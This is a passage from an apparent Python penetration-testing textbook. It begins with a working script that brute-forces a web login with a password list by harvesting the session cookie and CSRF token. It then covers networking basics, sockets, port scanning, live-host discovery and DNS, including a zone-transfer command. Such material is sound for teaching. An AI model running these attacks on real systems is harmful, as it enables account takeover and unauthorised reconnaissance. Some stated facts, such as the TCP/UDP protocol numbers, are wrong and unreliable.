3.  import requests
4.  from bs4 import BeautifulSoup
5.  import re
6.  import colorama
7.  from colorama import Fore, Back, Style

9.  url = input("Enter Target URL: ")
10.  users = "admin"
11.  password_list = input("Enter Password List: ")
12.  pf = open(password_list, "r")
13.  passwords = pf.readlines()
14.  pf.close()
15.  done = False
16.  print("Cracking " + url + "\n")

We started to import our needed modules from line 3 to line 7. We imported requests, which is a standard library that can be used for HTTP requests through Python. We will know more about the request module in [Chapter 8](#ch08.xhtml), Analyze Web Applications with Python.

We imported the second module BeautifulSoup, which is the Python standard library for pulling data from Extensible Markup Language (XML), Hypertext Markup Language (HTML) files, and re, which provides the regular expressions regex or regexp that uses special characters for specific pattern search. Finally, we imported (colorama) to print out colored results.

From lines 9 to 11, we use input () for entering the targeted URL as well as password lists, and we put the username as admin since it is the default username for many applications.

In the above code, from lines 12 to 14, we read the password list and the lines inside the list, and then we command Python to close reading in line 14 (that line is optional as Python automatically closes the file after reading). In line 15, we set done as a global variable that is equal to False as we are going to use it later; if we find any result, it will be set to True. In line 16, we print out cracking along with the URL in our Terminal to know what domain we are targeting. Try:

17.  r = requests.get(url, timeout=10)
18.  except ConnectionRefusedError:
19.  print("Server Unavailable - Exit")

21.  session_id = re.match("PHPSESSID=(.*?);", r.headers["set-cookie"])
22.  session_id = session_id.group(1)
23.  print("Session-id: " + session_id)
24.  cookie = {"PHPSESSID": session_id}
25.  soup = BeautifulSoup(r.text, "html.parser")
26.  user_token = soup.find("input", {"name":"user_token"})["value"]
27.  print("User_Token: " + user_token + "\n")

The second part of our script starts from line 18, as we start with trying our code with try-except. In line 19, we set r to requests.get, which signifies sending a GET request to open the targeted URL, and then we set the response timeout to 10 seconds. In lines 20 and 21, we except if the server refuses our connection, which in that case will print out Server Unavailable.

In line 23, we use regular expressions using the re.match function to find out the PHPSESSID, and r.headers to send cookies from our request. In line 24, we set session_id group 1, which represents the first matching subgroups in a tuple which is the PHPSESSID. Finally, we print out the session ID. In line 26, we set the cookie variable to session ID.

In line 27, we set the Soup variable to BeautifulSoup class, which will be created from an HTML document, and parser the settings as HTML. The r.text is the first value to give it the HTML string from the website. In line 28, we use soup.find to search for data value user token and print it out in line 29:

29.  for password in passwords:
30.  if not done:
31.  password = password.rstrip()
32.  payload = {"username": users,
33.  "password": password,
34.  "Login": "Login",
35.  "user_token": user_token}

37.  reply = requests.post(url, payload, cookies=cookie, allow_redirects=False)

39.  result = reply.headers["Location"]
40.  print("Trying: " + users + ", " + password)

42.  if  "index.php"  in result:
43.  print(Fore.GREEN + "Attacking Results! \nUser: " + users + " \nPassword: " + password)
44.  done = True
45.  else:
46.  break

In line 31, we use the for loop so we can try every password in the list. In line 32, we use the if condition in done: The global variable equivalent to False in line 15. In line 33, we remove any trailing characters, which are the spaces. From line 34 to line 37, we create our payload, which contains the username, password, login, and user token.

In the first part of line 39, we reply to a post request which contains the URL and the payload. The second part of the line contains the cookies, and the redirection is set to False to prevent it.

From lines 41 to 42, we reply to the headers. In line 44, in case index.php was in the results displayed on the page that will be shown after successfully logging in, the results (which are the username and the passwords that are used for logging in) should be printed. In that case, the global variable done will be set to True.

When we run our script, the result should be as in the following screenshot:

![](images/Figure_3.15.png)

Figure 3.15: Executing code attacking web authentication using dictionary

As we can see above, when we entered our target URL and password file located in the same folder, it printed out the session ID and user token, and finally, it gave us the right credentials.

[Conclusion](#contents.xhtml_sc2_125a)

In this chapter, we started our journey by learning about SMTP and the different commands that are sent between the client and the server. We were also introduced to different SMTP Python modules and the way to use them to investigate the STMP Open Relay. Then, we learned how to use Hydra to crack an FTP server and how to create a Python script to brute force an FTP server using the word lists. Then, we moved on to SSH and how to use the pexpect Python module to brute force remote SSH. Moreover, we learned how to use the paramiko Python module to connect to remote SSH and upload our files. Finally, we learned how to use burp suite to attack web applications’ login pages using brute force and how to use the method using Python.

In the next chapter, we are going to thoroughly explore Ethernet and Wi Fi networks and how they work in the background. We are also going to learn about IP, TCP, and UDP headers and how the handshake connections work for both TCP and wireless. In the practical part, we will get familiar with Python socket library and how to use it to perform TCP and UDP scan, identify live hosts; and how to use socket against DNS.

[General questions](#contents.xhtml_sc2_126a)

1.  SMTP (RSET) command is responsible for closing the connection between client and server. True/false
2.  OpenRelay SMTP vulnerability occurs due to missing SMTP patching. True/false
3.  (email.mine.text) handles all communication features between SMTP clients and servers. True/false
4.  550 SMTP response code means the request is accepted successfully. True/false

[Programming questions](#contents.xhtml_sc2_127a)

1.  (pexpect) Python module automates other services such as (SSH, FTP, Telnet). True/false
2.  (paramiko) is used to connect to FTP and execute commands. True/false
3.  (regexp) are special characters that help in specific pattern searches. True/false
4.  In Python, we can mix between Unicode strings (str) and 8-bit strings (bytes) instead of regular expressions. True/false
5.  (stdout) is for writing a file, as it can be used for command input. True/false

[Programming challenge](#contents.xhtml_sc2_128a)

You won a penetration testing project. When you scan the external alive hosts, you identify the SMTP server. Create a Python script that can brute-force the SMTP server you have found.

[Answers](#contents.xhtml_sc3_129a)

General questions:

1.  False
2.  False
3.  False
4.  False

Programming questions:

1.  True
2.  True
3.  True
4.  False
5.  False

# [CHAPTER 4Python Services Identifications: Ports and Banner](#contents.xhtml_ch04a)

[Introduction](#contents.xhtml_sc2_130a)

In this chapter, we will dig deeper into network communication by learning how ethernet networks operate, how communication takes place, and what the three-way handshake is. This should take us deeper inside IP, TCP, and UDP packet headers and enable us to understand every single bit of those headers. We will also understand how wireless communication works by understanding the four-way handshake that wireless networks rely on.

The practical part will start by using Python to uncover different services and collect the banner information for each service. In addition to the way of using the socket library to conduct TCP and UDP scans, we will learn how to identify live hosts within the network and use the socket library to play with DNS.

[Structure](#contents.xhtml_sc2_131a)

In this chapter, we will cover the following topics:

*   Deeper inside systems communication
*   Ethernet networks
*   Ethernet frames architecture
*   Wireless networks
*   IP packet architecture
*   TCP packet header
*   UDP packet header
*   TCP three-way handshake
*   Wireless four-way handshake
*   Services uncovered by Python
*   Python port scanner
*   Python live host check
*   Python DNS

[Objectives](#contents.xhtml_sc2_132a)

By the end of this chapter, you will gain an understanding of several foundational concepts and practical skills crucial for establishing any type of network connection. Initially, we will delve into the OSI 7 layers of the Open Systems Interconnection (OSI) model, which are fundamental for understanding network architecture and facilitating connections. Following this, we will explore the structure of Ethernet frames, alongside the architecture and headers of IP, TCP, and UDP packets. This theoretical foundation will enable you to comprehend the mechanics behind 3-way and 4-way handshakes, which are instrumental in establishing a full network connection.

Transitioning to the practical aspect of this chapter, we will introduce the Socket library in Python, elucidating its purpose and how it serves as a pivotal tool in network programming. You will learn how to create server and client scripts, laying the groundwork for more advanced network interactions. Furthermore, this hands-on section will equip you with the ability to craft scripts capable of performing TCP port scans and checking for live hosts within both internal and external networks using the ping method. Additionally, you will acquire the skills to scan for DNS records, further broadening your network programming capabilities. Through these exercises, you will not only grasp the theoretical underpinnings of networking but also how to apply these concepts in real-world scenarios, enhancing your proficiency in network communication and analysis.

[Deeper inside systems communication](#contents.xhtml_sc2_133a)

When penetration testers conduct a VAPT assessment on any web application or network level, it is very important to identify the live services of any running application on the target host. But before knowing how to identify live services, we need to understand how communication occurs between two hosts or servers in the first place.

When two hosts attempt to communicate through an internal network or across the internet, they use something called a protocol, which is a set of rules that defines the communication method between two hosts. Examples of protocols are TCP, IP, UDP, ARP, DHCP, and FTP.

Every host has a numerical label called an IP address, which is the network address. There are two types of IP addresses: A private address that is assigned inside the network (For example, 192.168.125.1) and a public address that is assigned to connect through the internet. Also, every host has a physical address called MAC, which is an identifier for each host.

When the hosts connect, they begin to exchange data through something called a port, which is a logical channel that the data goes through. On the other hand, a socket address is a combination between the IP and port for the local node.

The first communication standard ever developed was made by the International Organization of Standardization OSI in 1974\. OSI’s architecture has seven layers; each layer has its specific function to perform, and we are going to read more details about each layer.

The following figure shows us the OSI 7 layers and an example of the types of data and applications used in each layer:

![](images/Figure_4.1.png)

Figure 4.1: OSI 7 layers

In OSI 7 layers, the communication happened from the top all way down to the physical layer:

*   Layer 7 (Application): This is the layer that produces data and that the end-user interacts with. This layer is also called the desktop layer. For example, web browsers and different applications.
*   Layer 6 (Presentation): In layer 6, the operating system operates with data. The main functions of this layer are encryption, translation, and compression. In other words, this layer translates data from the application layer to the network format and vice versa. For example, MPEG, ASCII, GIF, and TIFF.
*   Layer 5 (Session): In this layer, the communication between two devices or applications is coordinated. It terminates conversations and dialogues between applications at each end. For example, NetBIOS, SQL, RPC, and NFS.
*   Layer 4 (Transport): This layer handles the amount of data sent between end systems, manages the delivery of the packets, and ensures that the sent data is complete. It also checks for data errors and flows control. For example, TCP - UDP.
*   Layer 3 (Network): This layer is responsible for addressing and routing the data as it transfers the packets from source to destination. Hence, routers and IP addresses are in this layer. For example, IP, IPX, and DDP.
*   Layer 2 (Data Link): In this layer, the packets are encoded and decoded into bits that are organized into frames. This layer also ensures hop-to-hop delivery and handles errors in the physical layer, flow control, and frame synchronization.

    Datalink is divided into two sub-layers: The Media Access Control (MAC) layer and the Logical Link Control (LLC) layer. The MAC layer is responsible for controlling how the computer on the network gains access to data, while the LLC layer is responsible for flow control and error checking. For example, PPP, FDDI, ATM, IEEE 802.5/ 802.2, IEEE 802.3/802.2, HDLC, and Frame Relay.

*   Layer 1 (Physical): In this layer, bits are transferred across the network either electrically, mechanically, or through radio waves. It covers many media and devices, such as cables, receivers, and repeaters.

[Ethernet networks](#contents.xhtml_sc2_134a)

An ethernet network is a standard communication protocol that is embedded in both software and hardware. Ethernet is used for building a local area network which is a computer network that interconnects a group of computers and devices. Those computers share information through cables and wires.

There are two types of networks. One is Fast Ethernet, which can transfer data from 10 to 100 Mbps. It is based on MAC protocol. The second type is Gigabit Ethernet which can transfer data up to 1000 Mbps.

However, ethernet is mostly used in Local Area Networks (LANs) because it is easy to implement and allows low cost. Ethernet is also used in Wide Area Networks (WANs), which is a combination of many LAN networks geographically separated. Wireless Local Area Networks (WLANs) are different from ethernet as WLAN uses radio frequency (RF) technology to transfer data over the air.

[Ethernet frames architecture](#contents.xhtml_sc2_135a)

A frame is used when data travels from host to host. Frames are generated from layer 2 in TCP/IP stack, and they communicate through the hardware address MAC. Once the frames are generated from layer 2, they pass to layer 1 (physical) to put them into a format for sending.

Every ethernet consists of many elements. The first part of the frame is the header that holds the source and destination MAC address. The middle part of the frame holds the actual data. The frame ends with something called a checksum that verifies the integrity of the data and checks for any data contraption.

The following figure shows the architecture of frames of TCP port - UDP port will be the same:

![](images/Figure_4.2.png)

Figure 4.2: TCP architecture frame

To understand the architecture of Ethernet frames, it is essential to break down their components and their respective roles in data transmission. Each part of the frame plays a crucial role in ensuring that data is accurately sent and received across a network. Here is a closer look at the key elements of an Ethernet frame and what they signify:

*   Preamble: It notifies the system receiving the data that it will start framing and enables synchronization. (Part of frame header)
*   SFD: It shows that the next byte will begin with the destination MAC.
*   Destination MAC: The MAC of the receiving host.
*   Source MAC: The MAC of the sending host.
*   Type: It holds the type of protocol inside the frame. For example, IPv4 or IPv6.
*   Data and Pad: It holds the actual data being sent. Pad is added to ensure meeting the minimum length requirements, which is 46 Bytes. (The middle part of the frame)
*   FCS: The checksum that detects any corrupted data. (End of the frame)

[Wireless networks](#contents.xhtml_sc2_136a)

When we attack wireless networks, we use the same concept that we apply in Ethernet networks, as the attacker must be in the same range of Services Set Identifier (SSID) or the wireless name. We use the access points (AP) that are differentiated by access point MAC address. Once we successfully attack the access point, we become a part of the network but only within the IP ranges that are identified by the access point. So, let us understand what layer two headers look like.

[IP packet architecture](#contents.xhtml_sc2_137a)

IP is responsible for moving packets around the network. The data is taken from layer 4 (Transport) and divided into packets in layer 3 (Network).

The following figure shows us the architecture of the IP packet:

![](images/Figure_4.3.png)

Figure 4.3: Architecture of the IP V4 packet

In the architecture of the Internet Protocol (IP), specifically within the framework of IP packets, several fields define the structure and behavior of data transmission across networks. These fields are essential for the proper routing, delivery, and processing of data packets. Each field serves a specific function, from identifying the version of the IP protocol being used to specifying the type of service, managing packet fragmentation, and ensuring data integrity. Here is a closer look at these key components of an IP packet:

*   Version: It is related to the protocol version. For example, IPv4.
*   IHL: It is the internet header length: The length of the entire IP.
*   Type of services: It consists of two parts: The Differentiated Services Code Point (DSCP) and the Explicit Congestion Notification (ECN). It provides information about the network congestion seen in the route.
*   Total length: It is the length of the entire IP packet that includes the IP header and the IP payload.
*   Identification: When we send a fragmented IP packet, all the fragments share the same identification number so they can identify the original IP packet they belong to.
*   Flags: Sometimes, an IP packet is too large to handle, and as required by network resources, flags can tell if the packet can be fragmented or not. It is always set to 0.
*   Fragment offset: It provides the exact position of the fragment in the original IP packet.
*   Time to live: To avoid lopping in the network, every packet is sent with a TTL value, which tells the network the number of hops this packet can cross. With every hop, its value decreases by one until the value reaches zero.
*   Protocol: It informs the network layer at the destination host which protocol the packet belongs to. For example, the ICMP protocol number is 1, UDP is 6, and TCP is 17.
*   Header checksum: It is used for the entire header error checking.
*   Source address: 32-bit of the address of the sender of the packet.
*   Destination address: 32-bit of the address of the receiver of the packet.
*   Options: It is used when the IHL value is more than 5\. Options may hold values for options like security time stamps. It is an optional field.

The IPv6 header format is simpler than the IPv4 header. So, let us see the differences between them through the following figure:

![](images/Figure_4.4.png)

Figure 4.4: Architecture of the IPv6 packet

As we can see, the header size of IPv6, just like the source and destination IP, is 128 bits which is much bigger than IPv4\. Fields like length, flags, identification, and so on do not exist in IPv6, as in IPv6, we do not have the Options field, but we have extension headers. We also have a Hop Limit that indicates the maximum number of routers that the packet can pass.

Let us read and understand the TCP and UDP header formats.

[TCP packet header](#contents.xhtml_sc2_138a)

The Transmission Control Protocol (TCP) is used in the transport layer protocol. It works alongside the IP, which provides a reliable transport service among the processes using the network layer that is provided by the IP protocol. TCP also provides a full-duplex connection and uses port numbers on each endpoint to track connections between them. So, let us take a look at the TCP header format in the following figure:

![](images/Figure_4.5.png)

Figure 4.5: TCP packet header

The following are the functions of the fields in the TCP packet header:

*   Source port: This field is 16 bits that hold the port address of the data segment sending application.
*   Destination port: This field is also 16 bits but holds the port address of the receiving application.
*   Sequence number: It is a 32-bit field that holds the sequence number. It specifies the first byte of the data in the current message. In case the segments are received out of order, the sequence number is used to reassemble the message at the receiving end.
*   Acknowledgment number: It is a 32-bit field that holds the acknowledgment number. In other words, it shows that the previous bytes have been received successfully.
*   Header length: It is a 4-bit field that indicates the number of 32-bit words in the TCP header, as the header length is variable.
*   Flags: There are six flags in the TCP header, which are:
    *   URG: Indicates the URGENT pointer that holds valid data.
    *   ACK: Indicates that the acknowledgment number is valid.
    *   PSH: Indicates that the receiver should pass the data to the application as soon as possible.
    *   RST: Resets the connection.
    *   SYN: Synchronizes sequence numbers to initiate a connection.
    *   FIN: The connection should be terminated.
*   Windows size: This indicates the window size of sending TCP in bytes.
*   Checksum: This field indicates the error control that checks if the header was damaged during transfer or not.
*   Urgent pointer: This field is used when the URG flag is set, which means that data needs to reach the receiving process at the earliest.
*   Options: Indicates various TCP options.
*   Data: This field contains the upper-layer information.

[UDP packet header](#contents.xhtml_sc2_139a)

UDP is limited to TCP because its header is smaller. It is the simplest way for the transport layer as it takes the data from the network layer, attaches it to the header, and sends it to the user. Unlike TCP, the UDP header size is fixed and does not provide a guarantee to deliver the datagram to the user’s application.

UDP is used by some applications as they require high speed to send data. Some examples of applications that use UDP are Trivial File Transfer Protocol (TFTP), Simple Network Management Protocol (SNMP), Network Time Protocol (NTP), and DHCP.

The following figure will show us what a UDP header format looks like:

![](images/Figure_4.6.png)

Figure 4.6: UDP packet header

The following are the functions of the fields in a UDP packet header:

*   Source port: It is a 16-bit field that represents the port of the sending application.
*   Destination port: It is a 16-bit field that represents the port of the receiver application.
*   Length: It is a 16-bit field that combines the UDP Header with the encapsulated data.
*   Checksum: It is a 16-bit field that holds a UDP Header, IP Pseudo Header, and encapsulated data.

The rationale behind understanding the TCP and UDP header format is that many attacks rely on the understanding of the TCP header. An example is the TCP RST attack. Another example is TCP SYN Flooding, in which an attacker relies on continuously sending a TCP SYN to every port of the target machine, while the target machine expects the sender to send SYN-ACK as part of a 3-way handshake connection. Let us read more about the 3-way handshake in the next section.

[TCP three-way handshake](#contents.xhtml_sc2_140a)

When two hosts attempt to connect, TCP establishes a process called a three-way handshake to start the session. TCP allows one side to start a connection, and the other side has the option to accept or reject the connection.

TCP has two types of OPEN connections. One type is Active Open which starts when a client uses TCP to start a connection by sending a TCP SYN message. The other type is Passive Open which starts when the server side is listening for an active open connection from the clients.

Let us have a look at what a TCP 3-way handshake looks like through the following figure:

![](images/Figure_4.7.png)

Figure 4.7: The 3-way handshake diagram

As we can see, the communication is established through these steps:

1.  Synchronize Sequence Number (SYN): When a client attempts to start a communication with a server, it sends a segment SYN that informs the server that the client wants to start a communication.
2.  SYN + ACK: The server responds to the client with SYN-ACK. Acknowledgment (ACK) is sent if it receives SYN from the client.
3.  ACK: The client acknowledges the response from the server, and then the client and the server establish a successful connection, allowing data to be transferred between them.

The following figure shows the 3-way handshake connection using Wireshark, which is a famous packet analyzer:

![](images/Figure_4.8.png)

Figure 4.8: The 3-way handshake in Wireshark

As we can see, the SYN flag has been set.

[Wireless four-way handshake](#contents.xhtml_sc2_141a)

It is different in wireless communication; when a client attempts to communicate to the Access Point (AP), it needs to be secure. So, communication occurs within four frames called the 4-way handshake between the client and the AP. This 4-way handshake is applied in 802.1X authentication or when we use a pre-shared key.

Let us take a look at the next diagram to understand how the 4-way handshake works:

![](images/Figure_4.9.png)

Figure 4.9: The 4-way handshake diagram

Before we disassemble and discuss the four frames, let us understand some terms that we came across from the preceding figure:

*   Extensible Authentication Protocol (EAPOL-Key) over LAN (EAPOL): It is a network port authentication that is used in IEEE 802.1X.
*   ANonce: This is a random number that is generated by the access point.
*   SNonce: This is a random number that is generated by the client.
*   MIC: This is a message integrity check which is used to verify by the access point if the message is corrupted or modified.
*   Group Temporal Key (GTK): It is used to encrypt the broadcasts and multicasts between the access point and multiple client devices. Also, it is a key that is shared among all client devices.
*   Pairwise Transit Key (PTK): It is a key that is used to encrypt all the uni-cast traffic between the client and the access point.

Now let us discuss the 4-way handshake and how it works between the client and the server:

*   Frame 1: The access point sends the EAPOL-Key frame that holds the ANonce for the PTK generation. The client will use that massage to generate the SNonce and derive the PTK.
*   Frame 2: The client sends the EAPOL-Key frame, which holds the SNonce, RSNE, and MIC. The client derives the PTK. The MIC is 1 bit and is confirmed by the access point.
*   Frame 3: The access point sends the message 3 EAPOL-Key frame and derives the PTK. The MIC is verified.
*   Frame 4: The client sends the fourth frame and the last EAPOL-Key frame to the access point. It notifies the access point if a temporal key is installed; then, a secure bit will be set.

[Services uncovered by Python](#contents.xhtml_sc2_142a)

As penetration testers, security consultants, or network administrators, scanning and identifying the open services inside the network is vital. From an offensive perspective, they are trying to detect the vulnerable services and exploit them, while from a defensive perspective, they are trying to detect the unused services that act as a door for criminals and try to disable them.

Next comes the socket concept, which is used nearly everywhere. There are many overviews of sockets. Therefore, we will read in the next section how to create the socket programming that helps us identify open services inside the network.

[Socket library](#contents.xhtml_sc2_143a)

Sockets are used to send messages across the network. We can say it is a bidirectional communication channel. In other words, it is an endpoint for communication between two machines. The socket library provides classes that handle common transport. Sockets can be used over different channels such as UNIX, TCP, UDP, and so on.

Sockets have two main primaries that control the way data is sent. The address family controls the OSI network layer protocol, and the socket type controls the transport layer protocol.

Python supports three address families. The most common, AF_INET, is used for IPv4 Internet addressing. IPv4 addresses are made up of four octal values separated by dots. For example, 10.1.1.5 and 127.0.0.1\. These values are more commonly referred to as IP addresses. Almost all internet networking is done using IP version 4 currently.

Python supports three address families. The most used is AF_INET which is used for IPv4\. F10.10.1.8, 127.0.0.1.

AF_INET6 is used for IPv6\. IPv6 is the newest version of internet protocol, but the implementation of IPv6 is still limited.

AF_UNIX is the address family for the UNIX domain sockets (UDS). UDS is a communication protocol that is available on POSIX-compliant systems and allows the operating system to pass the data from process to process without going through the network stack.

When we use a socket for Datagram Protocol (UDP), we use SOCK_DGRAM; while we use SOCK_STREAM for Transmission Control Protocol (TCP). Also, the socket includes functions for Domain Name Protocol (DNS), whose function is to convert the domain name into an IP address.

There are many API socket functions and modules. For example:

*   bind(): This is a method that binds the address hostname and port number to the socket.
*   listen(): This is used to start a TCP listener.
*   accept(): A method used to accept a TCP client connection and wait until the connection arrives.
*   connect(): This is used to actively initiate a TCP connection from the server side.
*   send(): This method is used to transmit TCP messages.
*   recv(): This method is used to receive TCP messages.
*   close(): This method is used to close the socket.
*   socket.gethostname(): This method is used to return the hostname.

Now let us practically learn how to create socket scripts to apply different functions. The following script will allow us to convert the domain name to an IP address:

![](images/Figure_4.10.png)

Figure 4.10: Script to convert the domain name to IP

As we can see in the preceding code, we have an import socket module, and we set the host variable to the website where we want to obtain its IP address. Finally, we use the socket.gethostbyname method to return the hostname.

Now, let us create a script that can connect to the FTP server through port 21 using the socket module:

![](images/Figure_4.11.png)

Figure 4.11: Script connecting to FTP

As we can see in the preceding code, we imported our socket module, and then we set the socket connection default time-out to two seconds. We can increase the seconds as needed. Afterward, we set the s variable to create a socket object socket.socket(). In the other line, we mention the IP address and the port we want to connect to, and then we set ans variable to receive data from the socket. Finally, we print our result:

![](images/Figure_4.12.png)

Figure 4.12: Connecting to FTP server on port 21 and receiving the banner

In the next section, we will create a connectable client and server. First, we will start by creating a simple server using Python, as shown in the following figure:

![](images/Figure_4.13.png)

Figure 4.13: Script – Creating a server

As we can see in the preceding code, in line 4, we set the server variable to create a socket object and specified the socket type to socket.SOCK_STREAM. The default protocol that was used is TCP.

In line 5, we set the host variable to socket.gethostname() to return the hostname. In line 6, we mentioned the port that will be used by the server. In line 7, we called server.bind,  which binds the address and port to the socket. In line 8, we used .listen method that sets up and starts the TCP listener and sets it to 6, which means the queue is up to 6 requests.

In line 9, we used the while True loop, which loops forever, and the limitation here is six queues. In line 10, we set the clientsock variable to .accept(), which establishes and accepts connection from the client. In line 11, we print the client’s IP address. In line 12, we printed out a message on the client’s terminal after a successful connection. In line 13, we used text encoding to convert to asci. Finally, we closed our socket connection.

Since we have just created our server script, let us now create the client script that will connect to our server, as shown in the following figure:

![](images/Figure_4.14.png)

Figure 4.14: Script – Creating a client to the server we created previously

As we can see in the code above, we imported our socket module, specified the socket type, and mentioned the socket.gethostname() to return the hostname and the same port number mentioned in the server script. In line 7, we used the connect() method to connect to the server script. In line 8, we set the msg variable to receive the data. Finally, we closed our socket connection.

So, let us now run our server and client script:

![](images/Figure_4.15.png)

Figure 4.15: Script: Simple client/server communication

As we can see in the preceding screen, our server is listening to port 9999. Once we run our client script, it will accept our connection and print out the client IP address on the terminal.

If we need to check our server script by viewing our socket state, we can use netstat in the bash terminal: netstate –na | grep '9999'. As a result, our server is listening to the following:

![](images/Figure_4.16.png)

Figure 4.16: Monitor our connection through netstat

As we can see in [Figure 4.16](#ch04.xhtml_fig4-16), we execute netstat –na | grep "9999" and it shows us our local IP is listening to port 9999.

[Python port scanner](#contents.xhtml_sc2_144a)

Socket library provides functions to create a port scanner script that will help penetration testers to conduct inspection phases in secure environments (environments that have restrictions on installing new tools such as NMAP).

Now, we will create a simple port scanner that will scan for open TCP ports:

![](images/Figure_4.17.png)

Figure 4.17: Script scan for TCP open ports

As we can see in the preceding figure, to separate flow execution that scans the target host and prints out results on the terminal once open ports are found, we imported the socket module and threading. In line 4, we extracted input from the target host user. In line 5, we set xx = 1 as a global variable.

In line 7, we created a function that does the actual work with one input, which is (port). In line 9, we mentioned the socket type, which is the default type of TCP protocol. In line 10, we set the connection timeout in seconds. In line 12, we used the (try-except) block to handle any possible error being found in the (try) block and being transferred to the except block. In line 13, we used the connect method to connect to the target host. In line 14, we printed out the result of open ports. In line 15, we closed the scanning socket.

In line 19, we used the for loop to scan the range of our chosen ports from 1 to 9000. In line 21, we used threading so we could scan the ports and print out the result simultaneously once they were found. Finally, in line 23, we started our threading. When we run our script, the result of open ports will be printed out as shown in the following screenshot:

![](images/Figure_4.18.png)

Figure 4.18: Script execution - Scan for OPEN TCP ports

As seen in [Figure 4.18](#ch04.xhtml_fig4-18), when we ran our script, we were able to identify all open ports in our target IP address.

[Python live host check](#contents.xhtml_sc2_145a)

When penetration testers start an internal network assessment, especially a black-box assessment, the first phase to conduct is to check for any live hosts so that they can carry on the trail to find any potential vulnerabilities. Before we create our script that can find live hosts, let us see some famous tools that are there and can do that.

One of the famous tools is Netdiscover which is seen in [Figure 4.19](#ch04.xhtml_fig4-19) which identifies live hosts using the ARP method and can scan multiple subnets. It also uses both active and passive methods.

Command: netdiscover -r <range>

![](images/Figure_4.19.png)

Figure 4.19: Netdiscover tool – Scan for live hosts

There is another tool that the penetration tester uses, which is fping. This tool uses Internet Control Message Protocol (ICMP) requests to check live hosts. If they reopened to ping ICMP requests, the command would be: fping -a -g 192.168.0.0/24, as (–a) is for detecting targets that are alive and (-g) is for generating a target list from a supplied IP netmask:

![](images/Figure_4.20.png)

Figure 4.20: The fping tool – Scan for live hosts

Our target is to create a Python script that detects any live nodes inside the network using the ping method. So, we can also add a simple list of IPs that we need to check whether they are live or not. There are many methods that we can apply when we identify live hosts. The following Python script will execute ping commands through the terminal:

![](images/Figure_4.21.png)

Figure 4.21: Script - Execute ping commands through the terminal

As we can see in the preceding script, we imported main modules, socket for host communications, OS to be able to read or write files from our disk, and finally, colorama for colored results.

In line 5, we took the list of IPs from the user as input. In line 7, we read the host’s file from the disk. In line 8, we removed new lines and read them as a single string. In line 10, we used the For Loop for hostsFile, which reads our hosts’ file. In line 12, we used the os.system() to execute our command (ping -c 1): 1, which  signifies that we only sent one packet to the target IPs. In line 13, we used the if condition: in case the host is live, we print host is online; otherwise, the host is offline.

The following is the result when we execute our script:

![](images/Figure_4.22.png)

Figure 4.22: Script - Execute ping commands through the terminal

We can modify our script to run existing tools like fping; all we need is to change the execution command:

![](images/Figure_4.23.png)

Figure 4.23: fping execution command

There are many methods that we can apply to discover live hosts in our network. The first one we learned about was reading the list of IPs and watching their response to our ping requests. The other method we will learn about is to scan the range of IPs as per Netmask, and we scan them in order, as shown in the following figure:

![](images/Figure_4.24.png)

Figure 4.24: Script scans the range of IPs based on Netmask

We used the sh module that enables us to write shell scripts in Python, and; and that gives us good features of Bash (such as pinping and command calling). We also used Colorama for the colored results. In line 4, we used the for loop to scan a specific IP address range in which we put the last octets (106-112) that need scanning. In line 5, we set the target to the IP address range we want to scan, and we added the last octets as a string which is from 106 to 112.

In line 7, we used the ping method -c 1 that sends one packet and /dev/null, which writes to stderr by default. From lines 9 until 11, we print out the results of whether the target is alive or dead. When we run our code, the result will be as follows:

![](images/Figure_4.25.png)

Figure 4.25: Script execution scan of the range of IPs based on Netmask

As seen in [Figure 4.25](#ch04.xhtml_fig4-25), our script was able to identify all live hosts.

[Python DNS](#contents.xhtml_sc2_146a)

Let us briefly read how DNS works before moving to the technical part, where Python scripts that can deal with DNS protocol will be created.

Domain Name System (DNS) is a protocol that translates domain names ([google.com](http://google.com)) to IP addresses when a user accesses those domains. Simply, the application performs a DNS query against the DNS server, providing the hostname. The DNS server takes the hostname and resolves it to the IP address so that the application can connect to it.

The DNS resolver checks if the provided hostname is available in the local cache or not. If not, it approaches many DNS name servers until it receives the IP of the service the user is looking for and returns it to the browser.

There are three types of DNS queries:

*   Recursive query: Where the DNS client sends a query to a DNS server that provides a name resolution. The DNS resolver responds with its resource records, or it cannot be found. The resolver starts with a recursive query which starts from the DNS root server until it finds the authoritative name server, which includes the IP address and any information for the requested hostname.
*   Iterative query: Where the DNS query asks the DNS server for the hostname resoluti7on. The DNS server should provide the best answer it has, provided that the DNS resolver has the relevant DNS records in the cache. In case not, it refers the DNS client to the root server or the authoritative name server.
*   Non-recursive query: Where DNS resolver immediately returns a DNS record as it is stored on the local cache.

There are many DNS records; however, we are going to discuss the top 10 DNS records. The DNS server’s role is to create DNS records that provide information about domains, hostnames, and IP addresses. The most common user DNS records are:

*   Address mapping record (A record): It stores the hostname and its corresponding IPv4 address.
*   IP version 6 address record (AAAA record): It stores the hostname and its corresponding IPv6 address.
*   Canonical name record (CNAME record): It refers to a domain or sub-domain to another domain, as it allows us to update the A record every time we make a change.
*   Mail exchange record (MX record): It refers to the SMTP email server for the domain, and it is used to route outgoing emails to the email server.
*   Name server records (NS record): It refers to NS Zone. For example, domain.com is delegated to a specific authoritative name server that provides the address of the name server.
*   Reverse-lookup pointer records (PTR records): It allows the DNS resolver to provide an IP address and receive the hostname (reverse DNS lookup).
*   A TXT (Text) record: It is a human-readable text. TXT records are dynamic and can be used for several purposes.
*   An SRV (Service) record: It refers one domain to another domain name by using a specific destination port. It allows specific services, such as VOIP, to be directed to separate locations.
*   Start of authority (SOA) record: It is a record that stores information about the name of the server, which provides the data for the zone.
*   Zone transfer: It is a primary DNS server that has the main copy of the zone and a secondary DNS server that keeps copies of the zone. Any changes applied to the primary DNS server reflect on the secondary servers.

The primary DNS server sends the changed data zone file to the secondary server using something called AXFR, which sends the whole data, while the opposite is IXFR which is the incomplete transfer. Usually, the DNS server allows only trusted IP addresses that are allowed to perform zone transfer, but sometimes, as a part of misconfiguration, an attacker can send an AXFR request to gather information about the zone like names, email addresses, and functionalities of all servers inside the domain. That can occur through commands line like: dig axfr domain.com @ns1.domain.com.

Python has many libraries to deal with DNS, such as resolving hostnames and zone transfer and supporting all DNS record types. For example, the following figure code can perform hostname lookup through the socket library:

![](images/Figure_4.26.png)

Figure 4.26: Script performs hostname lookup

The following script will gather all used records for any domain we want using the dns.resolver library:

![](images/Figure_4.27.png)

Figure 4.27: Script scan for DNS records

